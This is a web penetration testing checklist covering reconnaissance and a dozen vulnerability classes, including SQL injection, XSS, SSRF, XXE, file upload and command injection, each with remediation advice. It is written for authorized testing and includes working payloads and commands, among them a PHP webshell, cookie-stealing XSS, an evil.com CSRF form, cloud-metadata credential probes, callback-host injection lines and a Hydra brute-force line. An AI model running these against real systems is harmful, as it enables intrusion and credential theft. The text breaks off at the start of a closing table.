# WEB PENETRATION TESTING CHECKLIST
### A Practical Reference Guide for Web Application Security Testing
---
> **LEGAL DISCLAIMER:** This checklist is intended exclusively for use on systems and applications you are explicitly authorized to test. Unauthorized testing is illegal and unethical. Always obtain written permission before performing any security assessment. This document is for educational and professional use only.

---

## TABLE OF CONTENTS

1. Pre-Engagement Setup
2. Reconnaissance & Mapping
3. SQL Injection (SQLi)
4. Cross-Site Scripting (XSS)
5. Cross-Site Request Forgery (CSRF)
6. Insecure Direct Object References (IDOR)
7. Server-Side Request Forgery (SSRF)
8. Broken Authentication & Session Management
9. File Upload Vulnerabilities
10. Security Misconfigurations
11. XML External Entity Injection (XXE)
12. Command Injection
13. Sensitive Data Exposure
14. Post-Exploitation & Reporting Notes

---

## 0. PRE-ENGAGEMENT SETUP

### Tools to Install
- **Burp Suite Community/Pro** — https://portswigger.net/burp
- **OWASP ZAP** — https://www.zaproxy.org/
- **Nmap** — https://nmap.org/
- **ffuf** — https://github.com/ffuf/ffuf
- **sqlmap** — https://sqlmap.org/
- **nuclei** — https://github.com/projectdiscovery/nuclei
- **dalfox** — https://github.com/hahwul/dalfox
- **wfuzz** — https://github.com/xmendez/wfuzz
- **gobuster** — https://github.com/OJ/gobuster
- **curl** — pre-installed on most Linux/macOS systems
- **httpx** — https://github.com/projectdiscovery/httpx
- **subfinder** — https://github.com/projectdiscovery/subfinder
- **waybackurls** — https://github.com/tomnomnom/waybackurls

### Trusted Payload Resources
- PayloadsAllTheThings: https://github.com/swisskyrepo/PayloadsAllTheThings
- HackTricks: https://book.hacktricks.xyz
- PortSwigger Web Security Academy: https://portswigger.net/web-security

### Burp Suite Initial Configuration
- Set browser proxy to 127.0.0.1:8080
- Install Burp CA certificate in your browser
- Enable "Intercept" and configure scope to target domain only
- Turn on passive scanning for background coverage

---

## 1. RECONNAISSANCE & MAPPING

### Where to Start
- Gather all in-scope assets (domains, subdomains, IPs, APIs)
- Map the full attack surface before testing any individual vulnerability
- Note tech stack clues: frameworks, server headers, cookies, error pages

### Where to Check
- HTTP response headers (Server, X-Powered-By, X-Frame-Options, etc.)
- robots.txt, sitemap.xml, .well-known directory
- JavaScript source files for hidden endpoints, API keys, comments
- Login, registration, password-reset, and admin pages
- All URL parameters, form fields, cookies, and API endpoints

### Commands to Use

```bash
# 1. Subdomain enumeration
subfinder -d target.com -o subdomains.txt

# 2. Port and service discovery
nmap -sC -sV -oN nmap_scan.txt target.com

# 3. Directory and file brute-force
ffuf -u https://target.com/FUZZ -w /usr/share/wordlists/dirb/common.txt -o dirs.txt

# 4. Gather historical URLs from Wayback Machine
waybackurls target.com | tee wayback_urls.txt

# 5. Probe live hosts and gather response metadata
cat subdomains.txt | httpx -title -status-code -tech-detect -o live_hosts.txt

# 6. Automated vulnerability template scanning
nuclei -u https://target.com -t ~/nuclei-templates/ -severity medium,high,critical -o nuclei_results.txt

# 7. Fetch and review JavaScript files for secrets/endpoints
curl -s https://target.com/app.js | grep -E "(api|key|secret|token|password|endpoint)"
```

### What You Can Do
- Build a sitemap in Burp Suite (Spider / Crawl feature)
- Identify the tech stack to narrow down relevant vulnerability classes
- Document every unique parameter, endpoint, and data entry point
- Look for admin panels (/admin, /manager, /dashboard, /cpanel)
- Check for exposed .git directories: `curl https://target.com/.git/config`

---

## 2. SQL INJECTION (SQLi)

> **Full payload reference:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
> **HackTricks:** https://book.hacktricks.xyz/pentesting-web/sql-injection

### Where to Start
- Identify every user-controlled input that reaches a database query
- Prioritize login forms, search bars, ID parameters, and filter fields
- Tools: Burp Suite (Repeater/Scanner), sqlmap, Manual testing

### Where to Check
- URL parameters: `?id=1`, `?user=admin`, `?category=shoes`
- POST body fields: login forms, search forms, registration fields
- HTTP headers: `User-Agent`, `Referer`, `X-Forwarded-For`, `Cookie`
- JSON/XML API request bodies
- Hidden form fields

### Typical Patterns to Watch For
- Integer parameters (`id=1`) — classic injection point
- String parameters with quotes reflected in errors
- Error messages revealing DB type (MySQL, MSSQL, Oracle, PostgreSQL)
- Responses that change when adding `'`, `--`, `#`, `"`, `1=1`, `1=2`

### Manual Quick-Test Payloads
```
'
''
`
')
"))
' OR '1'='1
' OR '1'='1'--
' OR 1=1--
" OR 1=1--
admin'--
' UNION SELECT NULL--
1; SELECT SLEEP(5)--
1' AND SLEEP(5)--
```

### Commands to Use

```bash
# 1. Basic GET parameter injection test
sqlmap -u "https://target.com/page?id=1" --dbs

# 2. POST form injection
sqlmap -u "https://target.com/login" --data="username=admin&password=test" --dbs

# 3. Test with a Burp-captured request file
sqlmap -r request.txt --dbs --batch

# 4. Dump a specific database and table
sqlmap -u "https://target.com/page?id=1" -D target_db -T users --dump

# 5. Blind SQLi with time-based detection
sqlmap -u "https://target.com/page?id=1" --technique=T --dbs --batch

# 6. Bypass WAF with tamper scripts
sqlmap -u "https://target.com/page?id=1" --tamper=space2comment,between --dbs

# 7. Test cookie parameter
sqlmap -u "https://target.com/dashboard" --cookie="session=abc123; user_id=5" -p user_id --dbs

# 8. Manual time-based blind test with curl
curl -s "https://target.com/page?id=1' AND SLEEP(5)--" -o /dev/null -w "%{time_total}"
```

### What You Can Do
- **Confirm:** Add `'` — if an error appears, injection is likely. Use `--batch` with sqlmap to automate confirmation.
- **PoC:** Extract `@@version`, `database()`, or table names with sqlmap `--dbs`.
- **Escalate:** Try `--os-shell` (if high privileges), `--file-read` to read server files, or `INTO OUTFILE` for file write.
- **Chain:** Combine with IDOR to dump other users' data, or use extracted credentials to log in.
- **Fix (for report):** Use parameterized queries / prepared statements. Never concatenate user input into SQL strings. Apply least-privilege DB accounts.

---

## 3. CROSS-SITE SCRIPTING (XSS)

> **Full payload reference:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection
> **HackTricks:** https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting

### Where to Start
- Identify every place where user input is reflected back in the HTML response
- Types: Reflected (URL/param), Stored (database), DOM-based (JavaScript)
- Tools: Burp Suite, dalfox, manual testing

### Where to Check
- Search bars, comment boxes, profile fields, contact forms (Stored)
- URL parameters reflected in page content (Reflected)
- Hash fragments and URL parameters processed by JavaScript (DOM)
- Error messages that echo the input back
- HTTP headers: `Referer`, `User-Agent` if printed on page
- JSON responses rendered in HTML without sanitization

### Basic Test Payloads
```javascript
<script>alert(1)</script>
"><script>alert(1)</script>
'><script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
javascript:alert(1)
"><img src=x onerror=alert(document.cookie)>
<body onload=alert(1)>
```

### Commands to Use

```bash
# 1. Automated XSS scanning with dalfox
dalfox url "https://target.com/search?q=test"

# 2. Scan a list of URLs
dalfox file urls.txt --skip-bav

# 3. Blind XSS — use your own callback server (e.g., interactsh, XSSHunter)
dalfox url "https://target.com/search?q=test" -b "https://YOUR_INTERACTSH_URL"

# 4. Manual reflected test with curl
curl -s "https://target.com/search?q=<script>alert(1)</script>" | grep -i "<script>"

# 5. Use ffuf to fuzz XSS payloads
ffuf -u "https://target.com/search?q=FUZZ" \
     -w /path/to/xss-payloads.txt \
     -mr "<script>" -o xss_results.txt

# 6. DOM XSS hunting — grep JavaScript files
waybackurls target.com | grep "\.js$" | \
  xargs -I{} curl -s {} | grep -E "(innerHTML|document\.write|eval\(|location\.hash)"
```

### What You Can Do
- **Confirm (Reflected):** Inject `<script>alert(1)</script>` into a parameter and see if the browser executes it.
- **Confirm (Stored):** Submit XSS payload in a form; visit the output page and check if it fires.
- **PoC:** Use `alert(document.cookie)` to show session cookie theft is possible.
- **Escalate:** Use `fetch()` to exfiltrate cookies to your server. Try session hijacking by stealing and replaying the session cookie. Attempt keyloggers or credential harvesting via JS.
- **Chain:** XSS + CSRF to perform actions as the victim. XSS + stored admin pages for account takeover.
- **Fix (for report):** Encode all output (HTML-encode user-supplied data). Use Content Security Policy (CSP). Avoid `innerHTML`, use `textContent` instead. Validate and sanitize inputs server-side.

---

## 4. CROSS-SITE REQUEST FORGERY (CSRF)

> **Full payload reference:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CSRF%20Injection
> **HackTricks:** https://book.hacktricks.xyz/pentesting-web/csrf-cross-site-request-forgery

### Where to Start
- Find all state-changing actions: change email, password, transfer funds, delete account
- Check if those requests include CSRF tokens or rely on SameSite cookies
- Tools: Burp Suite (Generate CSRF PoC feature)

### Where to Check
- POST/PUT/DELETE/PATCH requests for any account-modifying action
- Whether requests validate the `Origin` or `Referer` header
- Whether a CSRF token is present AND validated server-side
- Whether the app accepts the same action via GET request

### Typical Patterns to Watch For
- State-changing requests with no CSRF token at all
- Tokens present but not validated (remove and re-submit)
- Tokens that are static/predictable
- `SameSite=None` cookies (no cookie-based CSRF protection)
- APIs accepting `text/plain` content-type (bypasses preflight)

### Commands to Use

```bash
# 1. Intercept and replay a request without CSRF token using Burp Repeater
# (Use Burp Suite GUI — Right-click request → Send to Repeater → Remove token → Send)

# 2. Test if the server validates the Referer header
curl -X POST "https://target.com/change-email" \
     -H "Referer: https://evil.com" \
     -H "Cookie: session=YOUR_SESSION_COOKIE" \
     -d "email=attacker@evil.com"

# 3. Test CSRF with a crafted HTML form (save as csrf_poc.html and open in browser)
cat > csrf_poc.html << 'EOF'
<html>
<body onload="document.forms[0].submit()">
  <form method="POST" action="https://target.com/change-email">
    <input type="hidden" name="email" value="attacker@evil.com"/>
  </form>
</body>
</html>
EOF

# 4. Check SameSite cookie attribute
curl -I "https://target.com/login" | grep -i "set-cookie"
```

### What You Can Do
- **Confirm:** Remove the CSRF token from a state-changing request in Burp Repeater. If it still succeeds, CSRF is confirmed.
- **PoC:** Create the HTML page above and host it. When a logged-in victim visits it, the action executes automatically.
- **Escalate:** Chain CSRF with XSS to auto-submit from a page the victim already trusts.
- **Fix (for report):** Implement synchronizer token pattern (random CSRF token per session/form). Use `SameSite=Strict` or `SameSite=Lax` cookie attributes. Validate `Origin`/`Referer` headers on the server.

---

## 5. INSECURE DIRECT OBJECT REFERENCES (IDOR)

> **Full payload reference:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Direct%20Object%20References
> **HackTricks:** https://book.hacktricks.xyz/pentesting-web/idor

### Where to Start
- Create two separate test accounts (User A and User B)
- With User A, capture all requests containing IDs or references
- Replay those requests authenticated as User B and observe if access is granted

### Where to Check
- URL path parameters: `/api/users/1234/profile`
- URL query parameters: `?invoice_id=5678&user=999`
- POST body fields: `{"order_id": 101, "user_id": 55}`
- Numeric IDs, UUIDs, filenames, document references in any context
- Headers: `X-User-ID`, `X-Account-ID`
- Indirect references (e.g., a username or email that maps to a record)

### Commands to Use

```bash
# 1. Increment/decrement ID in a GET request
curl -H "Cookie: session=USER_B_SESSION" "https://target.com/api/profile?user_id=1001"

# 2. Fuzz numeric IDs with ffuf
ffuf -u "https://target.com/api/orders/FUZZ" \
     -w <(seq 1 500) \
     -H "Cookie: session=USER_B_SESSION" \
     -mc 200 -o idor_results.txt

# 3. Test object access across accounts with Burp Repeater
# Capture User A's request for /api/invoice/1042
# Change session cookie to User B's → Send → Check if User B sees User A's invoice

# 4. UUID/GUID fuzzing — generate UUIDs from a list
ffuf -u "https://target.com/api/docs/FUZZ" \
     -w uuids.txt \
     -H "Cookie: session=USER_B_SESSION" \
     -mc 200

# 5. Test HTTP method switch (POST → GET, etc.)
curl -X GET -H "Cookie: session=USER_B_SESSION" "https://target.com/api/update-profile?user_id=9999&email=attacker@evil.com"
```

### What You Can Do
- **Confirm:** Access User A's resource while authenticated as User B. If the server returns data, IDOR is confirmed.
- **PoC:** Read another user's personal profile, messages, or orders using only their ID.
- **Escalate:** Find an admin object reference (e.g., `/api/admin/1`). Try write/delete operations on other users' resources.
- **Chain:** IDOR + information disclosure to enumerate valid IDs, then IDOR + privilege escalation to reach admin objects.
- **Fix (for report):** Implement server-side authorization checks on every object access. Never rely on obscurity (GUIDs alone are not security). Map objects to the authenticated user's session, not passed-in IDs.

---

## 6. SERVER-SIDE REQUEST FORGERY (SSRF)

> **Full payload reference:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery
> **HackTricks:** https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery

### Where to Start
- Find features that fetch remote content: URL importers, webhooks, PDF generators, image fetch-by-URL, Slack/email preview generators
- Set up an out-of-band callback server: Burp Collaborator, interactsh, or https://webhook.site
- Tools: Burp Suite, curl, nuclei SSRF templates

### Where to Check
- Any parameter accepting a URL: `?url=`, `?path=`, `?redirect=`, `?feed=`
- Webhook configuration fields, API endpoint fields
- Image upload "by URL" features
- PDF generation from URL inputs
- Internal service integrations (proxy, SSO, reporting features)

### Test Payloads
```
# Internal network probing
http://127.0.0.1/
http://localhost/
http://169.254.169.254/latest/meta-data/        (AWS metadata)
http://metadata.google.internal/computeMetadata/v1/  (GCP)
http://169.254.169.254/metadata/instance       (Azure)
http://192.168.0.1/
http://10.0.0.1/

# Protocol smuggling
file:///etc/passwd
dict://127.0.0.1:11211/stat
gopher://127.0.0.1:6379/_PING
```

### Commands to Use

```bash
# 1. Basic SSRF probe — check if server fetches your callback URL
curl "https://target.com/fetch?url=https://YOUR_INTERACTSH_URL"

# 2. AWS metadata service probe
curl "https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"

# 3. Internal port scanning via SSRF — iterate common ports
for port in 22 80 443 3306 5432 6379 8080 8443 9200; do
  echo -n "Port $port: "
  curl -s -o /dev/null -w "%{http_code}" \
    "https://target.com/fetch?url=http://127.0.0.1:$port/"
  echo ""
done

# 4. SSRF via POST body
curl -X POST "https://target.com/api/import" \
     -H "Content-Type: application/json" \
     -H "Cookie: session=YOUR_SESSION" \
     -d '{"import_url":"http://169.254.169.254/latest/meta-data/"}'

# 5. nuclei SSRF template scan
nuclei -u https://target.com -t ~/nuclei-templates/vulnerabilities/generic/ssrf* -o ssrf_results.txt
```

### What You Can Do
- **Confirm:** If your interactsh/webhook URL receives an HTTP request from the target server, SSRF is confirmed.
- **PoC:** Demonstrate internal metadata retrieval (e.g., AWS IAM credentials from `169.254.169.254`).
- **Escalate:** Probe internal services (Redis, Elasticsearch, internal admin panels). Use `gopher://` to send raw TCP payloads. Exfiltrate cloud credentials.
- **Fix (for report):** Validate and allowlist outbound request URLs. Block internal/private IP ranges server-side. Disable unnecessary URL-fetch features. Use a dedicated egress proxy that enforces allowlists.

---

## 7. BROKEN AUTHENTICATION & SESSION MANAGEMENT

> **HackTricks:** https://book.hacktricks.xyz/pentesting-web/login-brutforce
> **OWASP reference:** https://owasp.org/www-project-top-ten/

### Where to Start
- Target login, registration, password-reset, and MFA flows
- Analyze cookies and tokens (JWT, session IDs) for weaknesses
- Tools: Burp Suite (Intruder, Sequencer), Hydra, jwt_tool, hashcat

### Where to Check
- Login endpoint — rate limiting, lockout, response differences
- Session cookie attributes: `Secure`, `HttpOnly`, `SameSite`, expiry
- JWT tokens in Authorization headers or cookies
- Password-reset tokens in URLs or emails
- "Remember me" tokens
- Multi-step authentication flows for logic flaws

### Commands to Use

```bash
# 1. Brute-force login with Hydra
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com \
  http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials" -t 16

# 2. Username enumeration via response timing or content difference
ffuf -u https://target.com/login -X POST \
     -d "username=FUZZ&password=wrongpass" \
     -w /usr/share/wordlists/usernames.txt \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -mc 200 -ms 0

# 3. Analyze JWT token
# Install jwt_tool: pip install jwt_tool
jwt_tool <YOUR_JWT_TOKEN>

# 4. Test JWT with alg:none attack
jwt_tool <YOUR_JWT_TOKEN> -X a

# 5. Test JWT with weak secret brute-force
jwt_tool <YOUR_JWT_TOKEN> -C -d /usr/share/wordlists/rockyou.txt

# 6. Check session token entropy (Burp Suite Sequencer — use GUI)
# Or analyze tokens manually:
echo "YOUR_SESSION_TOKEN" | base64 -d | xxd

# 7. Password reset token predictability test — capture two tokens and compare
curl "https://target.com/reset-password?token=TOKEN_A"
curl "https://target.com/reset-password?token=TOKEN_B"

# 8. Test if old session is invalidated after logout
# Step 1: Login and copy session cookie
# Step 2: Logout
# Step 3: Use old cookie — if it still works, session invalidation is broken
curl -H "Cookie: session=OLD_SESSION_COOKIE" "https://target.com/dashboard"
```

### What You Can Do
- **Confirm:** If brute-force succeeds, or a JWT with `alg:none` is accepted, authentication is broken.
- **PoC:** Demonstrate login with guessed credentials, or replay a password-reset token to take over an account.
- **Escalate:** Use captured session tokens to impersonate users. Exploit JWT kid/jwks injection to sign arbitrary tokens.
- **Fix (for report):** Enforce rate limiting and account lockout. Use `HttpOnly`, `Secure`, `SameSite=Strict` cookies. Validate JWT signatures on the server. Invalidate sessions on logout. Use secure, unpredictable password-reset tokens with short expiry.

---

## 8. FILE UPLOAD VULNERABILITIES

> **Full payload reference:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files
> **HackTricks:** https://book.hacktricks.xyz/pentesting-web/file-upload

### Where to Start
- Identify all file upload endpoints (profile pictures, documents, imports)
- Understand where uploaded files are stored and how they are served
- Tools: Burp Suite (Intercept), curl, custom webshells

### Where to Check
- Profile picture uploads
- Document/attachment upload (PDF, CSV, etc.)
- Import features (XML, JSON, ZIP file imports)
- Any field where the server stores and re-serves user content

### Upload Bypass Techniques
- Change `Content-Type` header to allowed type (e.g., `image/jpeg`) while uploading `.php`
- Use double extensions: `shell.php.jpg`, `shell.jpg.php`
- Use null bytes: `shell.php%00.jpg`
- Change extension case: `shell.PHP`, `shell.Php`
- Use less-known executable extensions: `.phtml`, `.php5`, `.shtml`, `.asp`, `.aspx`
- Embed PHP inside a valid JPEG (polyglot file)
- Upload `.htaccess` to change extension handling

### Commands to Use

```bash
# 1. Basic upload bypass — spoof Content-Type
curl -X POST "https://target.com/upload" \
     -H "Cookie: session=YOUR_SESSION" \
     -F "file=@shell.php;type=image/jpeg" \
     -F "submit=Upload"

# 2. Upload a PHP webshell
echo '<?php system($_GET["cmd"]); ?>' > shell.php
curl -X POST "https://target.com/upload" \
     -H "Cookie: session=YOUR_SESSION" \
     -F "file=@shell.php" -F "submit=Upload"

# 3. Try double extension bypass
cp shell.php shell.php.jpg
curl -X POST "https://target.com/upload" \
     -H "Cookie: session=YOUR_SESSION" \
     -F "file=@shell.php.jpg" -F "submit=Upload"

# 4. Execute uploaded shell (if stored in web-accessible path)
curl "https://target.com/uploads/shell.php?cmd=id"

# 5. Fuzz upload filename extensions with ffuf
ffuf -u https://target.com/upload \
     -X POST \
     -H "Cookie: session=YOUR_SESSION" \
     -request upload_request.txt \
     -request-proto https \
     -w /path/to/extensions.txt:EXT \
     -mc 200

# 6. Upload SVG with embedded XSS
echo '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>' > xss.svg
curl -X POST "https://target.com/upload" \
     -H "Cookie: session=YOUR_SESSION" \
     -F "file=@xss.svg;type=image/svg+xml"
```

### What You Can Do
- **Confirm:** Upload a PHP file and access it via browser to see if it executes (`?cmd=id`).
- **PoC:** Use the webshell to execute `id`, `whoami`, or `cat /etc/passwd`.
- **Escalate:** Upload a full reverse shell. Pivot to RCE. Read server config files for credentials.
- **Fix (for report):** Validate file type server-side (magic bytes, not just extension). Store uploads outside the web root. Serve files through a download handler, not direct URL access. Rename uploaded files to random hashes. Use a CDN or separate domain to serve user content.

---

## 9. SECURITY MISCONFIGURATIONS

> **HackTricks:** https://book.hacktricks.xyz/network-services-pentesting
> **nuclei templates:** https://github.com/projectdiscovery/nuclei-templates

### Where to Start
- Scan for default credentials, exposed admin panels, directory listing, debug endpoints
- Check HTTP security headers on all responses
- Tools: nuclei, nikto, curl, nmap, gobuster

### Where to Check
- Admin interfaces: `/admin`, `/manager`, `/phpmyadmin`, `/wp-admin`, `/actuator`
- Stack traces and verbose error messages
- HTTP security headers (or lack thereof)
- CORS configuration (Access-Control-Allow-Origin: *)
- Default credentials on login pages
- Cloud storage buckets (open S3, GCS buckets)
- Exposed `.env`, `.git`, `config.php`, `web.config`, `backup.zip` files

### Commands to Use

```bash
# 1. Full misconfiguration scan with nuclei
nuclei -u https://target.com \
       -t ~/nuclei-templates/misconfiguration/ \
       -t ~/nuclei-templates/exposures/ \
       -o misconfig_results.txt

# 2. Check HTTP security headers
curl -I https://target.com | grep -iE "(strict-transport|x-frame|x-content|content-security|x-xss|referrer|permissions)"

# 3. Test for open CORS
curl -H "Origin: https://evil.com" -I https://target.com/api/user | grep -i "access-control"

# 4. Scan for exposed sensitive files
ffuf -u https://target.com/FUZZ \
     -w /path/to/sensitive-files.txt \
     -mc 200,301 -o exposed_files.txt
# Common files to look for: .env, .git/config, backup.zip, config.yml, .DS_Store

# 5. Directory listing check
curl -s https://target.com/uploads/ | grep -i "index of"

# 6. Scan for common admin panels
gobuster dir -u https://target.com \
             -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt \
             -t 50 -o gobuster_results.txt

# 7. Check for exposed Spring Boot Actuator endpoints
curl https://target.com/actuator/env
curl https://target.com/actuator/heapdump

# 8. Test S3 bucket misconfiguration
aws s3 ls s3://target-bucket-name --no-sign-request
curl https://target-bucket-name.s3.amazonaws.com/

# 9. Nikto quick scan
nikto -h https://target.com -output nikto_results.txt
```

### What You Can Do
- **Confirm:** If you access an admin page without login, see a verbose stack trace, or read a `.env` file, misconfiguration is confirmed.
- **PoC:** Demonstrate access to the misconfigured resource (screenshot + HTTP response).
- **Escalate:** Use exposed `.env` to find database credentials or API keys. Use open admin panel to create accounts or execute code. Exploit open S3 to read/write data.
- **Fix (for report):** Disable debug mode in production. Remove default credentials. Restrict admin access by IP or VPN. Add all recommended security headers. Block access to sensitive files in web server config. Enable CORS only for trusted origins.

---

## 10. XML EXTERNAL ENTITY INJECTION (XXE)

> **Full payload reference:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection
> **HackTricks:** https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity

### Where to Start
- Find XML input points: SOAP APIs, file uploads accepting XML/SVG/DOCX, data import features
- Look for `Content-Type: application/xml` or `text/xml` in requests
- Tools: Burp Suite, nuclei

### Where to Check
- XML-based API endpoints
- SVG image uploads
- DOCX/XLSX/PDF upload features (ZIP archives containing XML)
- SAML authentication endpoints
- RSS/Atom feed importers

### Test Payloads
```xml
<!-- Basic file read -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>

<!-- Out-of-band (blind) XXE — exfiltrate via DNS -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://YOUR_INTERACTSH_URL/?x=data">
]>
<root><data>&xxe;</data></root>

<!-- SSRF via XXE -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root><data>&xxe;</data></root>
```

### Commands to Use

```bash
# 1. Send XXE payload via curl
curl -X POST "https://target.com/api/parse" \
     -H "Content-Type: application/xml" \
     -H "Cookie: session=YOUR_SESSION" \
     -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>'

# 2. Test with interactsh for blind XXE
curl -X POST "https://target.com/api/parse" \
     -H "Content-Type: application/xml" \
     -H "Cookie: session=YOUR_SESSION" \
     -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://YOUR_INTERACTSH_URL">]><root>&xxe;</root>'

# 3. nuclei XXE template scan
nuclei -u https://target.com -t ~/nuclei-templates/vulnerabilities/generic/xxe* -o xxe_results.txt

# 4. Test SAML XXE (intercept SAML request in Burp and inject into the XML)
# Decode the SAMLRequest parameter from base64, inject XXE entity, re-encode and replay
```

### What You Can Do
- **Confirm:** If `/etc/passwd` contents appear in the response, XXE is confirmed.
- **PoC:** Read `/etc/passwd`, `/etc/hostname`, or application config files.
- **Escalate:** Read application source code or config files with DB credentials. Use XXE to pivot to SSRF.
- **Fix (for report):** Disable external entity processing in the XML parser. Use less complex data formats (JSON) where possible. Patch XML libraries to current versions.

---

## 11. COMMAND INJECTION

> **Full payload reference:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection
> **HackTricks:** https://book.hacktricks.xyz/pentesting-web/command-injection

### Where to Start
- Find features that invoke OS commands: ping/traceroute tools, file converters, report generators, DNS lookups
- Look for input parameters passed to shell functions

### Where to Check
- Web-based network tools (ping, whois, nslookup forms)
- File/image processing features
- Parameters like `host`, `ip`, `domain`, `filename`, `cmd`
- Any feature that shows real-time system output in the browser

### Quick Test Payloads
```
# Separators to try appending after legitimate input:
; id
| id
|| id
& id
&& id
` id `
$(id)
; sleep 5
| sleep 5

# Full examples (append to a hostname/IP field):
127.0.0.1; id
127.0.0.1 | whoami
127.0.0.1 && cat /etc/passwd
127.0.0.1 `id`
```

### Commands to Use

```bash
# 1. Test ping field for command injection
curl -X POST "https://target.com/ping" \
     -H "Cookie: session=YOUR_SESSION" \
     -d "host=127.0.0.1; id"

# 2. Time-based blind injection (look for ~5 second delay)
curl -X POST "https://target.com/ping" \
     -H "Cookie: session=YOUR_SESSION" \
     -d "host=127.0.0.1; sleep 5" \
     -o /dev/null -w "Time: %{time_total}s\n"

# 3. Out-of-band — trigger DNS lookup to your interactsh
curl -X POST "https://target.com/lookup" \
     -H "Cookie: session=YOUR_SESSION" \
     -d "domain=YOUR_INTERACTSH_URL; curl http://YOUR_INTERACTSH_URL"

# 4. Fuzz command injection payloads
ffuf -u https://target.com/ping \
     -X POST \
     -d "host=FUZZ" \
     -w /path/to/command-injection-payloads.txt \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -mc 200
```

### What You Can Do
- **Confirm:** If `; id` returns `uid=33(www-data)` in the response, command injection is confirmed.
- **PoC:** Execute `id`, `uname -a`, `cat /etc/passwd`.
- **Escalate:** Download and execute a reverse shell. Extract credentials from config files. Pivot to internal services.
- **Fix (for report):** Never pass user input directly to shell functions. Use language-native APIs instead of shell commands (e.g., Python's `subprocess` with argument lists, not shell=True). Validate and whitelist all inputs.

---

## 12. SENSITIVE DATA EXPOSURE

> **HackTricks:** https://book.hacktricks.xyz/pentesting-web/exposing-sensitive-information
> **PayloadsAllTheThings:** https://github.com/swisskyrepo/PayloadsAllTheThings

### Where to Start
- Review all HTTP responses for sensitive data leakage
- Check error messages, API responses, comments, and JS files
- Tools: Burp Suite, curl, grep, trufflehog, gitleaks

### Where to Check
- API responses containing more data than the UI shows (excessive data exposure)
- HTML comments in source code
- JavaScript files — API keys, secrets, endpoints, credentials
- Error messages leaking stack traces, DB schema, file paths
- HTTP response headers exposing internal server info
- Backup files, log files, cache files accessible via browser
- Client-side storage: `localStorage`, `sessionStorage`, cookies

### Commands to Use

```bash
# 1. Scan JS files for secrets
trufflehog filesystem ./downloaded-js-files/
# OR use gitleaks:
gitleaks detect --source ./downloaded-js-files/ -v

# 2. Grep for secrets in JS manually
curl -s https://target.com/app.js | grep -iE \
  "(api_key|apikey|secret|password|token|auth|bearer|private_key|aws_|db_pass)"

# 3. Check for data exposure in API vs UI
curl -H "Cookie: session=YOUR_SESSION" "https://target.com/api/profile/me" | python3 -m json.tool

# 4. Search HTML source for comments
curl -s https://target.com/ | grep -oE "<!--.*?-->"

# 5. Check for exposed log files
ffuf -u https://target.com/FUZZ -w /path/to/log-file-wordlist.txt -mc 200

# 6. Check cookie security attributes
curl -I https://target.com/login | grep -i "set-cookie"

# 7. Download all JS files and hunt for secrets
gospider -s https://target.com -o output_dir -d 2
find output_dir -name "*.js" -exec grep -l "secret\|api_key\|password" {} \;
```

### What You Can Do
- **Confirm:** If you find an API key, password, or PII in a JS file or API response, data exposure is confirmed.
- **PoC:** Document the exact URL, response, and what data was exposed.
- **Escalate:** Use exposed API keys to call third-party services. Use leaked credentials for authentication.
- **Fix (for report):** Never include secrets in frontend code. Strip verbose error messages in production. Implement field-level access control so APIs only return what the user is authorized to see. Use secrets management tools (HashiCorp Vault, AWS Secrets Manager).

---

## 13. POST-EXPLOITATION & REPORTING NOTES

### Chaining Vulnerabilities
- XSS + CSRF → Perform admin actions via victim's browser
- IDOR + SQLi → Enumerate IDs, then extract data via SQL
- SSRF + XXE → Internal service access through XML parsers
- File Upload + Command Injection → RCE via malicious file processing
- Open Redirect + Phishing → Credential harvesting via trusted domain

### Writing the Report
For each finding, document:
1. **Title** — Clear, concise vulnerability name
2. **Severity** — Critical / High / Medium / Low / Informational (use CVSS score if required)
3. **Affected URL/Parameter** — Exact location of the vulnerability
4. **Description** — What the vulnerability is and why it matters
5. **Steps to Reproduce** — Numbered, exact steps a developer can follow to verify
6. **Proof of Concept** — Screenshot, HTTP request/response, or video
7. **Impact** — What an attacker can realistically do if they exploit this
8. **Remediation** — Clear, actionable fix recommendation

### Risk Ratings Reference (CVSS v3)
- **Critical** — CVSS 9.0–10.0 (e.g., unauthenticated RCE)
- **High** — CVSS 7.0–8.9 (e.g., SQLi with data dump, auth bypass)
- **Medium** — CVSS 4.0–6.9 (e.g., stored XSS, CSRF)
- **Low** — CVSS 0.1–3.9 (e.g., missing headers, clickjacking)
- **Informational** — No direct impact, but worth noting

### Useful Report Templates and Resources
- OWASP Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- HackTricks: https://book.hacktricks.xyz
- PortSwigger Web Security Academy: https://portswigger.net/web-security
- CVSSv3 Calculator: https://www.first.org/cvss/calculator/3.1

---

## QUICK REFERENCE CHEAT SHEET

| Vulnerability     | Primary Tool      | First Payload / Check                          |
